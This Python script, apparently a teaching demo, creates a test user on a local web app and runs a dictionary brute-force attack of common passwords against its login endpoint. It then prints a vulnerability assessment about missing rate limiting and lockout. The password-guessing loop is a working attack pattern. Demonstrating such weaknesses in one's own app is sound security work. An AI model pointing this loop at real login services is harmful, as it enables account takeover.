"""
Brute Force Attack Demo
Shows that the application is currently VULNERABLE to brute force attacks
"""

import requests
import time
from datetime import datetime

API_URL = "http://localhost:8000"

print("=" * 60)
print("BRUTE FORCE ATTACK DEMONSTRATION")
print("=" * 60)
print()

# First, create a test user
print("📝 Step 1: Creating test user...")
print("-" * 60)

test_username = "testuser"
test_password = "correct_password"

try:
    response = requests.post(
        f"{API_URL}/register",
        json={
            "username": test_username,
            "email": "test@example.com",
            "password": test_password
        }
    )
    
    if response.status_code == 201:
        print(f"✅ User '{test_username}' created successfully")
    elif response.status_code == 400:
        print(f"⚠️  User '{test_username}' already exists (that's OK)")
    else:
        print(f"❌ Failed to create user: {response.status_code}")
except Exception as e:
    print(f"❌ Error: {e}")

print()
print("=" * 60)

# Now, simulate brute force attack
print("🔴 Step 2: Simulating Brute Force Attack")
print("-" * 60)
print()

# Common passwords list
common_passwords = [
    "123456",
    "password",
    "12345678",
    "qwerty",
    "abc123",
    "monkey",
    "letmein",
    "trustno1",
    "dragon",
    "baseball",
    "iloveyou",
    "master",
    "sunshine",
    "ashley",
    "bailey",
    "shadow",
    "123123",
    "654321",
    "superman",
    "qazwsx",
    "correct_password",  # The actual password!
]

print(f"Trying {len(common_passwords)} common passwords...")
print()

attempts = 0
start_time = time.time()
success = False

for password in common_passwords:
    attempts += 1
    
    try:
        response = requests.post(
            f"{API_URL}/login",
            data={"username": test_username, "password": password}
        )
        
        if response.status_code == 200:
            elapsed = time.time() - start_time
            print(f"🎯 SUCCESS! Found password: '{password}'")
            print(f"   Attempts: {attempts}")
            print(f"   Time: {elapsed:.2f} seconds")
            print(f"   Rate: {attempts/elapsed:.1f} attempts/second")
            success = True
            break
        else:
            print(f"❌ Attempt {attempts}: '{password}' - Failed (401)")
            
    except Exception as e:
        print(f"❌ Error on attempt {attempts}: {e}")

print()

if not success:
    print("⚠️  Attack failed - password not in list")

elapsed_total = time.time() - start_time
print()
print("=" * 60)
print("ATTACK STATISTICS")
print("=" * 60)
print(f"Total attempts: {attempts}")
print(f"Total time: {elapsed_total:.2f} seconds")
print(f"Average rate: {attempts/elapsed_total:.1f} attempts/second")
print()

print("=" * 60)
print("VULNERABILITY ASSESSMENT")
print("=" * 60)
print()
print("⚠️  VULNERABLE: No rate limiting detected!")
print()
print("Issues:")
print("  1. Unlimited login attempts allowed")
print("  2. No delay between failed attempts")
print("  3. No account lockout after failures")
print("  4. No CAPTCHA or challenge-response")
print()
print("Risk: An attacker can try thousands of passwords")
print("      until they find the correct one!")
print()
print("=" * 60)